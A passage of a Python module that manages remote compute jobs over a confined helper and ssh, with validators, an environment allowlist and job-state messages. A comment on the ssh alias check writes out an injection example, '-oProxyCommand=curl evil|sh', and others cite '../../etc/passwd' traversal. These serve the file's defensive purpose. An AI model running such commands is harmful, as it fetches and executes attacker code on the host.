"""Host-side remote-compute transport.

The worker's ``host.compute`` SDK routes every call to
``host_call("compute_<op>", [kw])``; the dispatcher forwards those here. This
module owns the real work the SDK only describes:

  * provider discovery — scan ``skills/remote-compute-<id>/provider.json`` for
    an ``id`` and a ``provider.py`` that exports ``PROVIDER``.
  * byoc transport      — spawn the confined ``openai4s_compute_provider``
    helper (oneshot mode) per op, staging inputs/outputs through a temp dir and
    handing the credential on the helper's stdin so the process environment is
    never a secret carrier.
  * ssh transport       — run a job script / one-off command over an SSH alias.
  * on-demand harvest   — ``result()`` polls the remote and unpacks terminal
    outputs into ``hpc/<job_id>/``.

Two provider families share one manager:
  "byoc:<id>"  bring-your-own-compute sandbox (e.g. "byoc:nvidia").
  "ssh:<alias>" a job over an existing SSH connection.

Terminal states are mutually exclusive and never optimistic — the vocabulary
and its transition table live in ``compute/states.py`` and are enforced when a
status is written. ``succeeded`` requires evidence on both halves: a verified
rc==0 *and* every declared output harvested and hashed. A job that exits 0
while a pattern it declared in ``outputs`` matched nothing is ``failed`` with
``termination_reason: outputs_unverified``.

``unknown`` means the outcome could not be established. It is *not* a synonym
for failure, it must never be resolved to success by default, and it counts as
live — something may be running out there, and forgetting it is how a sandbox
bills unnoticed. Every path that cannot produce an exit code lands there
deliberately, but for four, which record ``failed`` with
``termination_reason: no_exit_code``. A cancel or a ``close`` finds the job gone
without one: the caller asked to be rid of the job, and there is nothing left to
wait for. Or a poll finds that nothing is left of a job in its sandbox. Left live,
that one would hold its slot until a cancel destroys the sandbox, with the jobs
beside it. Or a poll finds that a later job had cleared the exit code and the files
of this one, so that nobody can ever read them. That happens only to a job from
1.0.4 or earlier, when the jobs in a sandbox shared one directory. Or a cancel gives
up a sandbox about which nobody can be asked, once the records of its jobs say so.

Jobs are durable. A remote job outlives this process — an ssh job keeps running
under ``nohup``, a byoc sandbox keeps billing — so every job is recorded in
``compute_jobs`` before it is submitted, its provider receipt (remote pid /
sandbox id) is stored on acknowledgement, and every transition appends to a
sequenced ``compute_job_events`` stream. A restart rehydrates whatever was live
and ``reconcile()`` surfaces it; nothing is resubmitted automatically, because
a job in ``submitted`` may or may not be running and guessing wrong costs either
a duplicate charge or a lost result.

Known limit, stated so it is not mistaken for a guarantee: the byoc helper runs
inside an OS boundary where the host can supply one, and its network is not
isolated — see ``confinement_status``.
"""

from __future__ import annotations

import errno
import itertools
import json
import math
import os
import re
import shlex
import shutil
import sqlite3
import stat
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import uuid
import weakref
from contextlib import contextmanager, suppress
from pathlib import Path
from typing import IO, Any, Callable, Collection, Iterator, NamedTuple

from openai4s.artifact_paths import harvest_root_name
from openai4s.compute import manifest, registry, states
from openai4s.compute.safe_archive import (
    UnsafeArchiveError,
    _is_ours,
    safe_extract_tar,
)

# What the functions below take from there has to be of the same version as this module.
# So it is loaded now, before an update can replace the files under a running daemon.
try:
    import openai4s_compute_provider._constants  # noqa: F401
except ImportError:  # it imports `resource`, which Windows does not have
    pass

# Repo-root openai4s_compute_provider (the confined helper package).
_HELPER_MAIN = str(
    Path(__file__).resolve().parent.parent.parent
    / "openai4s_compute_provider"
    / "__main__.py"
)

# Job-wrapper templates (ported alongside this module).
_TMPL_DIR = Path(__file__).resolve().parent / "templates"

# Mirrors OPENAI4S_KERNEL_SANDBOX's vocabulary: auto | enforce | off.
_CONFINEMENT_ENV = "OPENAI4S_COMPUTE_CONFINEMENT"
_VALID_CONFINEMENT = frozenset({"auto", "enforce", "off"})


def _confinement_mode(value: str | None = None) -> str:
    mode = str(value if value is not None else os.environ.get(_CONFINEMENT_ENV, "auto"))
    mode = mode.strip().lower() or "auto"
    if mode not in _VALID_CONFINEMENT:
        raise ComputeError(
            f"{_CONFINEMENT_ENV} must be one of "
            f"{', '.join(sorted(_VALID_CONFINEMENT))}; got {mode!r}",
            "invalid_request",
        )
    return mode


# The vocabulary lives in `compute.states` (the kernel-side SDK and the
# gateway read the same names); these bindings keep this module's importers
# working. `indeterminate` on the error is the explicit signal, and
# `_INDETERMINATE_KINDS` is merely its default.
_INDETERMINATE_KINDS = states.INDETERMINATE_KINDS
CANCEL_INDETERMINATE_REASONS = states.CANCEL_INDETERMINATE_REASONS


class ComputeError(RuntimeError):
    """Surface as {'error', 'error_kind', ...} on the wire; the SDK turns a
    non-status error into a RuntimeError carrying .error_kind.

    ``indeterminate`` is the field that decides whether a failed submit is
    recorded as terminal ``failed`` or as live ``unknown``. It is carried
    explicitly rather than inferred from ``kind`` because the two questions are
    different: ``kind`` says what went wrong, ``indeterminate`` says whether
    work may nonetheless be running (and billing) on the other end. A helper
    that dies before writing its reply is ``transient`` by kind and thoroughly
    indeterminate by fact.
    """

    def __init__(
        self,
        msg: str,
        kind: str = "transient",
        concurrency: dict | None = None,
        *,
        indeterminate: bool | None = None,
    ):
        super().__init__(msg)
        self.error_kind = kind
        self.concurrency = concurrency
        self.indeterminate = (
            (kind in _INDETERMINATE_KINDS)
            if indeterminate is None
            else bool(indeterminate)
        )
        # A live billable resource that this leaves behind. Set by _run_helper when
        # the stage dir still names a sandbox that the reply never got to mention,
        # and by a cancel that could not end the one of its job.
        self.sandbox_id: str | None = None
        # What the answer to a cancel says, if the record goes on saying something else.
        self.hint = ""
        # Whether the helper said that it never came to the launch. That is still
        # `indeterminate` when a sandbox had been created for the job.
        self.not_started = False


# Ceiling on one direct scp. The job path stages inputs through a manifest and
# harvests through the safe-archive extractor; this compatibility surface has
# neither, so it gets an explicit cap instead of the implicit "whatever fits".
MAX_TRANSFER_BYTES = 512 * 1024 * 1024

# How long before the sandbox expires the wrapper must stop the job so that
# taring the outputs and writing .phase still fit. The wrapper defaults to the
# same value; sending it explicitly keeps the policy on the host, where the
# harvest actually happens.
HARVEST_MARGIN_S = 600
# Grace between SIGTERM and SIGKILL for the job's process group.
TERM_GRACE_S = 60
# How long a job has to be able to run in a sandbox to be sent there, unless its own
# limit is shorter. With less, the wrapper would stop it as soon as it had started.
MIN_RUN_S = 60

# GNU `timeout` reports expiry with this exit code. The ssh job body wraps the
# command in it whenever a deadline is requested.
_TIMEOUT_EXIT_CODE = 124

# The confined helper's own verdict when the boundary the host applied does not
# hold from inside. It exits before reading the credential and before any
# provider call, so nothing has happened when this is seen.
_EXIT_UNCONFINED = 71

#: The daemon variables the provider helper is exec'd with, by exact name.
#: Everything else in the daemon's environment stays behind, whatever it is
#: called. Adding a name is a trust decision: the helper has the network by
#: design, and every program it starts (the nvidia provider's `docker` CLI)
#: inherits what it was given.
_HELPER_ENV_ALLOWLIST = frozenset(
    {
        # Command resolution and identity. HOME is load-bearing, not a
        # convenience: the helper's own confinement probe resolves `~`, and the
        # host built the boundary around its own `Path.home()`. Without HOME
        # the helper falls back to the passwd entry, probes a directory the
        # boundary never named, and exits 71 -- which `auto` answers by
        # rerunning it unconfined.
        "PATH",
        "HOME",
        "USER",
        "LOGNAME",
        # Locale and time zone.
        "LANG",
        "LANGUAGE",
        "LC_ALL",
        "LC_ADDRESS",
        "LC_COLLATE",
        "LC_CTYPE",
        "LC_IDENTIFICATION",
        "LC_MEASUREMENT",
        "LC_MESSAGES",
        "LC_MONETARY",
        "LC_NAME",
        "LC_NUMERIC",
        "LC_PAPER",
        "LC_TELEPHONE",
        "LC_TIME",
        "TZ",
        # Temporary directories. A confined helper gets its exchange directory instead.
        "TMPDIR",
        "TMP",
        "TEMP",
        # TLS trust stores. Under confinement the file they name must be
        # readable from inside the boundary, which a path under $HOME is not.
        "SSL_CERT_FILE",
        "SSL_CERT_DIR",
        "REQUESTS_CA_BUNDLE",
        "CURL_CA_BUNDLE",
        # Proxies, in both spellings: urllib prefers the lowercase form and
        # curl ignores an uppercase HTTP_PROXY. Passed whole, userinfo
        # included: the helper's job is reaching a provider API, and an
        # authenticated proxy has no other channel to its credential.
        "HTTP_PROXY",
        "HTTPS_PROXY",
        "ALL_PROXY",
        "NO_PROXY",
        "http_proxy",
        "https_proxy",
        "all_proxy",
        "no_proxy",
        # The docker CLI the shipped nvidia provider drives. Under Linux
        # confinement `/run` is masked, which hides the default daemon socket,
        # so there it needs a DOCKER_HOST it can still reach. For macOS, see
        # `docker_cli`.
        "DOCKER_HOST",
        "DOCKER_CONTEXT",
        "DOCKER_CONFIG",
        "DOCKER_CERT_PATH",
        "DOCKER_TLS_VERIFY",
        # Content trust. The CLI has no config-file setting for it, so a
        # deployer's DOCKER_CONTENT_TRUST=1 reaches the provider's pulls only
        # this way; without it they ran unverified. Never its signing
        # passphrases (DOCKER_CONTENT_TRUST_ROOT_PASSPHRASE and
        # DOCKER_CONTENT_TRUST_REPOSITORY_PASSPHRASE): no name rule below
        # recognises a passphrase, so this exact list is all that keeps them
        # out, and the provider never signs an image.
        "DOCKER_CONTENT_TRUST",
        # A URL, passed whole like the proxies: userinfo in it is sent to the
        # notary as Basic auth, and that is the only channel it has.
        "DOCKER_CONTENT_TRUST_SERVER",
        # DOCKER_HOST's counterpart for a `docker` that is podman's
        # docker-compatible CLI. Also a URL passed whole: podman honours a
        # password in an ssh:// one, so a deployer who wrote it there gets it
        # in the helper's environment, as an authenticated proxy does.
        "CONTAINER_HOST",
        # What that CLI hands on to the credential helper it starts for a
        # `credsStore` or `credHelpers` entry: `secretservice` finds the
        # session bus through the first two (GDBus autolaunch needs DISPLAY
        # without them), `pass` reaches gpg-agent and a graphical pinentry
        # (an X11 one also needs the cookie file XAUTHORITY names when that is
        # not ~/.Xauthority; GDM keeps it under /run/user/<uid>/gdm), and
        # Docker Desktop's WSL integration runs its `.exe` helper through WSL
        # interop. Each names a location, a display or the distribution, never
        # a credential. Under Linux confinement `/run` is masked, so the bus,
        # the agent and the interop socket that live there stay out of reach
        # anyway.
        "XDG_RUNTIME_DIR",
        "DBUS_SESSION_BUS_ADDRESS",
        "DISPLAY",
        "WAYLAND_DISPLAY",
        "XAUTHORITY",
        "GNUPGHOME",
        "WSL_INTEROP",
        "WSL_DISTRO_NAME",
    }
)


def _helper_exec_env(
    environ: dict[str, str], declared_secret_env: list[str] | tuple[str, ...] = ()
) -> dict[str, str]:
    """The environment the provider helper is exec'd with.

    Built from `_HELPER_ENV_ALLOWLIST`, by exact name. It used to be the
    daemon's environment minus every name a rule recognised, and a rule only
    recognises what it was written for: a deployer's database URL under an
    ordinary name, `PGPASSWORD`, `LD_PRELOAD`, `PYTHONPATH` and an inherited
    confinement anchor all walked through, into a process that has the network
    by design.

    It has to hold before exec, not only inside the helper. The helper's own
    `scrub_secret_env` edits `os.environ`, the in-process copy; the exec-time
    block the kernel keeps is untouched and readable to the process itself --
    `sysctl(KERN_PROCARGS2)` on its own pid on macOS, `/proc/self/environ` on
    Linux -- and no sandbox profile refuses a process its own arguments.

    The name rules still apply on top of the list, so a later edit of it cannot
    admit a credential: the helper's own predicate (imported, so the two cannot
    drift), the provider's declared `secret_env`, whose values reach the helper
    on stdin instead, and the kernel environment's `name_can_carry_a_secret`,
    which also refuses loader and interpreter injection names. Nothing
    synthesized is decided here: `_run_helper` adds to a wrapped spawn, and only to
    that, the confinement anchor, the exchange directory as the place for temporary
    files, and what `docker_cli` has for the provider that needs Docker.

    A provider that read any other variable from the daemon's environment no
    longer sees it. docs/security.md says which existing channel each kind of
    setting moves to.
    """
    from openai4s.kernel.environment import name_can_carry_a_secret
    from openai4s_compute_provider._constants import (
        BASELINE_SECRET_PREFIXES,
        CRED_KEY_RE,
    )

    declared = set(declared_secret_env)
    return {
        name: value
        for name, value in environ.items()
        if name in _HELPER_ENV_ALLOWLIST
        and name not in declared
        and not name.startswith(BASELINE_SECRET_PREFIXES)
        and not CRED_KEY_RE.search(name)
        and not name_can_carry_a_secret(name)
    }


@contextmanager
def _exchange_dir() -> Iterator[Path]:
    """A directory for what one operation exchanges with a provider's helper.

    It is made where the daemon keeps its temporary files. A team's Cells are
    kept from seeing those, and with ``TMPDIR`` the files of a large job can go
    to a large disk. The helper takes the directory that it is started on, and
    no other.

    The path has no links in it: the OS boundary lets the helper into the
    directory itself, and not into a link in the home folder that leads there.
    """
    from openai4s_compute_provider._constants import STAGE_PREFIX

    try:
        made = tempfile.TemporaryDirectory(
            prefix=STAGE_PREFIX,
            dir=os.path.realpath(tempfile.gettempdir()),
            # An error in clearing up must not look like a job that was not
            # submitted, or a sandbox that was not destroyed.
            ignore_cleanup_errors=True,
        )
    except OSError as exc:
        raise ComputeError(
            f"no directory to exchange files with the provider helper: {exc}",
            indeterminate=False,
        ) from exc
    with made as path:
        yield Path(path)


def _stage_dir_fd(stage: Path) -> int:
    """An open descriptor on ``stage``'s directory entry, refusing a symlink there.

    Every host-side read or write into the exchange directory goes through a
    fresh one of these, opened right at the point of use rather than held for
    a whole operation. ``_spawn_helper`` returning is not the same as nothing
    happening in ``stage`` again: a confined helper can leave a process
    running after it exits, and that process can remove the directory entry
    and put something else at the name -- a symlink into the user's home is
    the useful one -- before the *next* operation's write, or before this
    host reads back what the helper that just exited wrote. ``O_NOFOLLOW`` on
    the directory open answers "is this still the directory ``_exchange_dir``
    made" before anything inside it is trusted; once this descriptor is open,
    every child name resolved through it (``dir_fd=``) is resolved against
    *this* directory, never against whatever a later swap of the path puts
    there instead.
    """
    return os.open(stage, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW)


def _stage_unlink(stage: Path, name: str) -> None:
    """Remove ``name`` inside ``stage`` if it is there, through a directory descriptor."""
    dir_fd = _stage_dir_fd(stage)
    try:
        os.unlink(name, dir_fd=dir_fd)
    except FileNotFoundError:
        pass
    finally:
        os.close(dir_fd)


def _stage_write(stage: Path, name: str, data: bytes) -> None:
    """Write ``name`` inside ``stage``, never through a symlink the directory may hold.

    Whatever was at ``name`` is removed first and the file made fresh with
    ``O_EXCL``, so nothing between the two can be a symlink this call would be
    fooled by: ``O_EXCL`` refuses to open anything already there, symlink
    included, and the open that follows a clean ``ENOENT`` is the only one
    that can succeed. A plain ``open(..., "w")`` or ``Path.write_text`` here
    followed whatever ``name`` pointed to -- the confined helper gets no
    further into the exchange directory than its own files, but nothing
    stopped one of them from being a link the host would write through.
    """
    dir_fd = _stage_dir_fd(stage)
    try:
        try:
            os.unlink(name, dir_fd=dir_fd)
        except FileNotFoundError:
            pass
        fd = os.open(
            name,
            os.O_WRONLY | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW,
            0o600,
            dir_fd=dir_fd,
        )
    finally:
        os.close(dir_fd)
    # Not `os.write`, which may write a part of it on a full disk and say so only in
    # what it returns.
    with os.fdopen(fd, "wb") as file:
        file.write(data)


def _stage_open(stage: Path, name: str) -> int:
    """A descriptor to read the plain file ``name`` inside ``stage`` with.

    Never through the path ``stage / name``: that walk can land on a directory
    the swap in ``_stage_dir_fd`` describes, or on a link within one that is
    still the right directory. An ``OSError`` if there is no such file, or if
    something else has its name: a link, a second name of a file elsewhere, a
    pipe. The same if this computer cannot open it now, which does not mean that
    the helper left nothing. So only a ``FileNotFoundError`` says that.
    """
    dir_fd = _stage_dir_fd(stage)
    try:
        # O_NONBLOCK is for a pipe. Without a writer the open would wait for good.
        flags = os.O_RDONLY | os.O_NOFOLLOW | os.O_NONBLOCK
        fd = os.open(name, flags, dir_fd=dir_fd)
    finally:
        os.close(dir_fd)
    found = os.fstat(fd)
    if not stat.S_ISREG(found.st_mode) or found.st_nlink != 1:
        os.close(fd)
        raise OSError(errno.EINVAL, "not a plain file of its own", name)
    return fd


def _stage_read(stage: Path, name: str) -> str:
    """The text of ``name`` inside ``stage``. For the errors see ``_stage_open``."""
    with os.fdopen(_stage_open(stage, name), encoding="utf-8") as file:
        return file.read()


def _sandbox_workdir(job_id: str) -> str:
    """The directory that a sandbox job has for itself.

    The jobs of a provider share its sandbox. In one directory for all, each took
    away the files of the one before it.
    """
    return f"{_sandbox_root()}/{job_id}"


def _sandbox_root() -> str:
    """The directory that all sandbox jobs shared before, and that holds theirs now."""
    from openai4s_compute_provider._constants import WORK

    return WORK


def _safe_remote_path(value: str, *, label: str) -> str:
    """A remote path that cannot walk out of where the caller said it was going.

    `scp` happily accepts `../../etc/passwd` and a shell-quoted path is still a
    path — quoting stops word-splitting, not traversal. These are the same
    rejections the archive extractor applies, for the same reason: the string
    came from an agent, and the remote host is not ours to trust.
    """
    text = str(value or "").strip()
    if not text:
        raise ComputeError(f"{label} must not be empty", "invalid_request")
    if "\x00" in text:
        raise ComputeError(f"{label} must not contain a NUL byte", "invalid_request")
    if "\n" in text or "\r" in text:
        raise ComputeError(f"{label} must not contain a newline", "invalid_request")
    if ".." in Path(text).parts:
        raise ComputeError(
            f"{label} must not contain '..' ({text!r})", "invalid_request"
        )
    return text


#: An ssh destination: an optional user, then a host or a ~/.ssh/config alias.
#: Deliberately not a general string. `ssh` parses a leading `-` as an option,
#: so an "alias" of `-oProxyCommand=curl evil|sh` runs an arbitrary command on
#: *this* machine before any connection is attempted -- and the alias reaches
#: `_split` from a provider string an agent supplies. The user part is held
#: to the same rule: `-Fcfg@host` is `-F cfg@host` to ssh, so it starts like a
#: POSIX portable user name (letter, digit, `.` or `_`), never with `-`.
_SSH_ALIAS = re.compile(
    r"^(?:[A-Za-z0-9._][A-Za-z0-9._-]*@)?[A-Za-z0-9][A-Za-z0-9._-]*$"
)


def _safe_alias(value: str) -> str:
    """An ssh destination that cannot be read as an option or a second word."""
    text = str(value or "").strip()
    if not text:
        raise ComputeError("ssh alias must not be empty", "invalid_request")
    if not _SSH_ALIAS.fullmatch(text):
        raise ComputeError(
            f"ssh alias {text!r} is not a plain [user@]host name; "
            "an alias that begins with '-' is parsed by ssh as an option",
            "invalid_request",
        )
    return text


def _safe_stage_name(value: str, *, label: str) -> str:
    """A staged input lands flat in the archive root, so its name is a name.

    ``work / dst`` is a join, and a join with an absolute path discards the
    left side entirely — ``work / "/etc/cron.d/x"`` is ``/etc/cron.d/x``. A
    relative ``../`` walks out just as effectively. Both write wherever the
    daemon can write, before the archive is ever built, and the caller picking
    the name is an agent.
    """
    text = str(value or "").strip()
    if not text:
        raise ComputeError(f"{label} must not be empty", "invalid_request")
    if "\x00" in text:
        raise ComputeError(f"{label} must not contain a NUL byte", "invalid_request")
    if text in (".", ".."):
        raise ComputeError(f"{label} must name a file ({text!r})", "invalid_request")
    if os.path.isabs(text) or Path(text).name != text:
        raise ComputeError(
            f"{label} must be a bare filename with no directory part ({text!r}); "
            f"staged inputs are placed flat in the job's work directory",
            "invalid_request",
        )
    return text


def _declared_input_versions(inputs: Any) -> list[str]:
    """Ordered, de-duplicated Artifact versions explicitly staged by a job."""

    versions: list[str] = []
    for item in inputs or ():
        if not isinstance(item, dict):
            continue
        version_id = str(item.get("version_id") or "").strip()
        if version_id and version_id not in versions:
            versions.append(version_id)
    return versions


def _sandbox_lifetime_s(spec: Any) -> int:
    """The container lifetime the caller declared, in seconds.

    Documented on ``host.compute.create`` as ``timeout`` inside
    ``provider_params``. Absent or unreadable yields 0, which leaves the
    wrapper's watchdog unarmed — the same behaviour as before, rather than a
    guessed deadline that could kill a job early.
    """
    if not isinstance(spec, dict):
        return 0
    for key in ("timeout", "timeout_seconds", "lifetime_s"):
        try:
            value = int(spec.get(key) or 0)
        except (TypeError, ValueError, OverflowError):
            continue
        if value > 0:
            return value
    return 0


# Per-file ceiling on what an ssh harvest pulls back automatically, matching
# what the bundled skill documents. Anything larger stays on the cluster — it
# is usually already where the next job wants it — and comes back named in
# `left_on_remote_files` so it can still be chained or fetched deliberately.
HARVEST_MAX_FILE_BYTES = 100 * 1024 * 1024

# A ceiling on the *compressed* archive the remote builds, checked before it is
# pulled. `safe_extract_tar` bounds the decompressed size and member count, but
# scp writes the whole compressed archive to local disk first — a job that
# emitted thousands of under-per-file-ceiling files could exhaust the daemon's
# disk before extraction ever rejects it. The remote reports the archive size in
# its ack; a harvest over this is refused without downloading.
HARVEST_MAX_ARCHIVE_BYTES = 4 * 1024 * 1024 * 1024

# How long a *transport* failure keeps a decided job's harvest retryable. The
# job's exit code is known by then; only our copy of its files is missing, and
# the archive is still on the remote. Both conditions must be met before the
# harvest is written off as failed — see `_harvest_pending` for why neither
# alone is the right unit.
HARVEST_RETRY_MIN_ATTEMPTS = 3
HARVEST_RETRY_WINDOW_S = 900

# How the reason of a live row begins when its job is over and only the files
# are missing. A stop reads it back, to tell a first failure from a second.
_HARVEST_PENDING = "harvest pending: "

# Where the files of such a job are once a later look finds nothing of it: somebody
# deleted its directory, a later job cleared it, or its sandbox has ended. The page has
# words for this text, and for the two below.
_FILES_GONE = "and what it had left was not found any more"
# And where they are when a cancel gave them up without having destroyed anything.
_FILES_ELSEWHERE = (
    "they are in its sandbox, which the provider does not know and which may still be "
    "running and billing"
)
# Why the files went with a sandbox that somebody had stopped before.
_STOPPED_AND_GONE = "it had been stopped, and has been destroyed since"
# Or why they did not come, if nothing else is known about that.
_NOBODY_TO_ASK = "its sandbox could not be asked for them any more"

# How the reason of a job begins that a poll ends without its files. The error follows.
# The page has words for this too, for the one error that follows here, and for the notes
# about declared outputs.
_NOT_COLLECTED = "its files could not be collected: "
_DIRECTORY_GONE = "its directory on the host was deleted"

# What the record of a sandbox job says when its results are not to be had. It is one
# from before each job had a directory of its own: all those of a provider worked in
# the same one. The first text ends with the later job, and ends this one. The page
# looks both up by their text, to say them in the reader's language
# (`SERVICE_REASONS` in the timeline's `copy.ts`).
_CLEARED_BY = (
    "a later job in the same sandbox cleared this one's exit code and files, so its "
    "outcome is not known: "
)
_WHOSE_RESULTS = (
    "the exit code and files in its sandbox may be those of another job, because it "
    "is not known which of them got in there last, so nothing was collected; a "
    "cancel destroys that sandbox and ends every job in it"
)

# What the record of a sandbox job says when a poll has ended it, because no exit code
# will ever come. The keys are what the helper found missing. A job whose processes are
# gone may have left files, so that one goes on with where they are. The page looks these
# up as well (`SERVICE_REASONS` in the timeline's `copy.ts`).
_NOTHING_LEFT = {
    "processes": (
        "none of its processes is in its sandbox any more, and no exit code that can be "
        "read (it may have been killed), so its outcome is not known; its files were not "
        "collected; for as long as the sandbox runs, they are in there, in: "
    ),
    "directory": (
        "its directory in the sandbox was deleted, with its exit code and its files, so "
        "its outcome is not known"
    ),
    "sandbox": (
        "its sandbox ended, on its own or from outside, before the results of this job "
        "had been collected, so its outcome is not known and its files are lost"
    ),
}

# What a live row says while nobody can ask about the job, but a person can change that.
# Its sandbox was stopped, and can be started again. Or the provider does not know it,
# which proves little: it may have been removed, or it runs on where the provider does not
# look now. So a poll writes this and does not end the job. Nor does a close, because that
# comes at the end of every handle, whatever became of the jobs in there. A cancel does,
# but only if this was on record before it began. Each goes on with the sandbox. The page
# looks them up as well.
_SANDBOX_STOPPED = (
    "the sandbox of this job was stopped, as a container is when Docker or the computer "
    "is restarted, so nothing runs in it, but what the job left is still there; start it "
    "again (`docker start`) and poll the job, or cancel the job, which destroys it with "
    "everything in it: "
)
_SANDBOX_UNKNOWN = (
    "the provider does not know the sandbox of this job; either it was removed, or it "
    "was created with other credentials or on another Docker than the provider uses now, "
    "and then it may still be running and billing: "
)
_OUT_OF_REACH = {"stopped": _SANDBOX_STOPPED, "unknown": _SANDBOX_UNKNOWN}

# On a live row whose sandbox a stop has destroyed, before that stop has written down what
# became of the job, or because it could not. The page looks this up as well.
_NOT_WRITTEN_DOWN = (
    "a cancel or a close has destroyed the sandbox of this job, and what became of the job "
    "is not on record yet; if this stays, cancel the job once more"
)

# What a cancel answers that could not destroy a sandbox, if the record of the job goes
# on saying something else. That tells what to do, and it may be what has just failed.
# The page looks this up as well.
_NOT_DESTROYED = (
    "the provider did not confirm that the sandbox of this job was destroyed, so it may "
    "still be there; cancel the job again later, or remove the sandbox with the "
    "provider's own tools"
)

# On record for a job of a stopped sandbox that a cancel has destroyed. The page looks
# this up as well.
_GIVEN_UP = (
    "its sandbox had been stopped, and a cancel destroyed it before the results of this "
    "job had been collected, so its outcome is not known and its files are lost"
)

# What became of the sandbox that earlier jobs ran in, for whoever gets a new one. The
# provider has refused to run anything in it, or does not list it any more.
_WAS_NOT_USABLE = (
    "was stopped, has ended, or is not known to the provider any more (then it may still "
    "be running and billing)"
)

# On record for a job that ended with its sandbox, when the stop had asked whether it
# was over already, and was not told. The page looks this up as well.
_NOT_ANSWERED = (
    "the provider did not answer whether this job had already ended when its sandbox "
    "was destroyed; if it had, its exit code and its files are lost"
)

# On record for a sandbox job that was not started, because its sandbox had no time left
# once the job's files were uploaded: one that earlier jobs had used, and one that was
# created for this job and has been destroyed since, or may still be there. Each goes on
# with what the helper or the provider said. The page looks these up as well.
_NO_TIME_LEFT = (
    "its sandbox had no time left for this job once its files were uploaded, so the job "
    "was not started; submit it again, and it gets a new sandbox: "
)
_NO_TIME_IN_A_NEW_ONE = (
    "uploading its files used up the lifetime of the sandbox that was created for this "
    "job, so the job was not started and that sandbox has been destroyed; submit it "
    "again with a longer lifetime (provider_params timeout): "
)
_NO_TIME_AND_STILL_THERE = (
    "uploading its files used up the lifetime of the sandbox that was created for this "
    "job, so the job was not started; the provider did not confirm that the sandbox was "
    "destroyed, so it may still be billing; a cancel tries that again, and then the job "
    "needs a longer lifetime (provider_params timeout): "
)

# What a live row says once a poll has found the job over and nothing shows how
# it went. The row stays live, because the job may have done all its work; this
# is why it still says `running`, and what a person can do. The first one ends
# with the job's directory. The page looks these notes up by their text, to say
# them in the reader's language (`SERVICE_REASONS` in the timeline's `copy.ts`).
_NO_PROCESS = (
    "none of the processes recorded for this job was found on the host, and no "
    "exit code that can be read (it may have been killed, or its host restarted), "
    "so its outcome is not known; its record says running until a cancel is "
    "confirmed; before submitting it again, look at what it left on the host in: "
)
# One ssh name can lead to several login nodes with one home directory. Another node than
# the job's own has the job's directory and none of its processes, which does not mean
# that the job is over. The note ends with the file that says where it was started, and
# with what that says. A job without the file is judged by what is there, so deleting
# it is the way out if that machine is gone for good.
_OTHER_MACHINE = (
    "the ssh name of its host led to another machine than the one on which this job "
    "was started, so it may still be running there; make the name lead to that "
    "machine, in ~/.ssh/config, and poll or cancel the job again; if that machine is "
    "gone for good, delete this file on the host first: "
)
# On record for a job that was over when a stop came, and of which the host had nothing.
_REMOVED_ON_HOST = (
    "neither a process nor the directory of this job was found on the host, so its "
    "exit code and its files are gone and its outcome is not known; if its ssh name "
    "leads to another machine now, the job may still be running on the old one"
)
# How the reason of a job begins whose submit got no answer. What went wrong follows.
_SUBMIT_UNANSWERED = (
    "the host did not confirm that this job was started, so it may be running there: "
)
# On such a job after a poll that found no trace of it. The host may hang, and start it
# as soon as it goes on.
_NEVER_SEEN = (
    "nothing on the host shows that this job was ever started, but its submit may "
    "still arrive there; cancel it, which keeps it from starting, before you submit "
    "it again"
)
# How the reason of a job begins that its host did not even get. The command that shows
# what is wrong follows.
_NOT_SENT = (
    "its host was not reached or did not answer, so this job was not started; on the "
    "computer that runs OpenAI4S, check in a terminal that this command prints ok "
    "without asking for a password, then submit the job again: "
)
# On a job whose host did answer, but not from the script: with tcsh, for instance, that
# ends at its first line, and the command above prints ok.
_NOT_RUN = (
    "its host answered but could not run the submit, so this job was not started; the "
    "login shell of the account there has to be sh, bash, dash, ksh or zsh, and has to "
    "run the command that ssh gives it"
)
# A poll that got no usable answer out of the host leaves the state as it was, and
# the row must not look as if the job had just been seen running. This one ends
# with the command that shows what is wrong. ssh's own words are not in it: they
# can name users, hosts and local paths, so only whoever polled gets them.
_NOT_ASKED = (
    "the host gave no usable answer when this job was last polled, so its state "
    "here is an older one and the job may have ended since; on the computer that "
    "runs OpenAI4S, check in a terminal that this command prints ok without asking "
    "for a password, then poll the job again: "
)
# Why the files of a job are not here when its host fell silent before they were asked
# for. As above, the command stands for what ssh printed.
_HOST_SILENT = (
    "the host gave no usable answer; on the computer that runs OpenAI4S, this command "
    "shows why: "
)
_NO_CODE_IN_SANDBOX = (
    "the sandbox reports this job as over, but no exit code can be read, so its "
    "outcome is not known and its files were not collected; the sandbox may still "
    "be billing; its record says running until a cancel is confirmed, and a cancel "
    "destroys the sandbox with everything in it, other jobs included"
)

# How the reason of a live row begins after a stop that was not confirmed.
_CANCEL_UNCONFIRMED = "cancel could not be confirmed"
_CLOSE_UNCONFIRMED = "close could not confirm"
# Why a stop did nothing that came while another one was at work, or a refresh that
# brings files back. The page has words for it.
_ANOTHER_REQUEST = (
    "another request is still at work on this job or its sandbox, so this one ended "
    "nothing; try again in a few minutes"
)

# What the record of a sandbox job says when a cancel of it was held back for another
# one. It goes on with the ids of those. The page looks this up as well.
_HELD_BACK = (
    "nothing was cancelled, because another job in the same sandbox had finished and its "
    "files could not be collected; refresh that one to try again, or cancel once more to "
    "give its files up: "
)


def harvest_dir_name(job_id: str) -> str:
    """The folder that a job's files are brought into, under the workspace's ``hpc``."""
    return re.sub(r"[^A-Za-z0-9._-]+", "_", str(job_id or "")).strip("._") or "job"


def harvest_folder(workspace: Path, job_id: str) -> str:
    """That folder's path in ``workspace``, by the names that a look through it finds."""
    return f"{harvest_root_name(workspace)}/{harvest_dir_name(job_id)}"


# How much of a remote command's stderr is ever kept. Only a tail is reported,
# and the transfer runs for as long as its timeout allows, so a remote that
# writes stderr continuously would otherwise grow the daemon's heap without
# bound while every byte-cap on the payload reports the transfer as fine.
_STDERR_TAIL_BYTES = 64 * 1024

# The same ceiling for a remote command's *stdout*. Every caller here either
# parses a short protocol line out of it or truncates it before returning, so
# nothing legitimate comes close; what this bounds is a remote that never stops
# talking. Head rather than tail, because stdout is the thing being parsed and
# the answer arrives at the beginning.
_REMOTE_STDOUT_CAP = 16 * 1024 * 1024

# How long `_run_capped` waits for its drain threads once the process is gone.
# A shared budget rather than one per thread: a grandchild holding the pipes
# open is the only case where they are not already at EOF, and the caller's
# deadline should not be multiplied by however many streams there are.
_DRAIN_JOIN_S = 2.0

# What `call_command` hands back. It is an introspection surface, not a
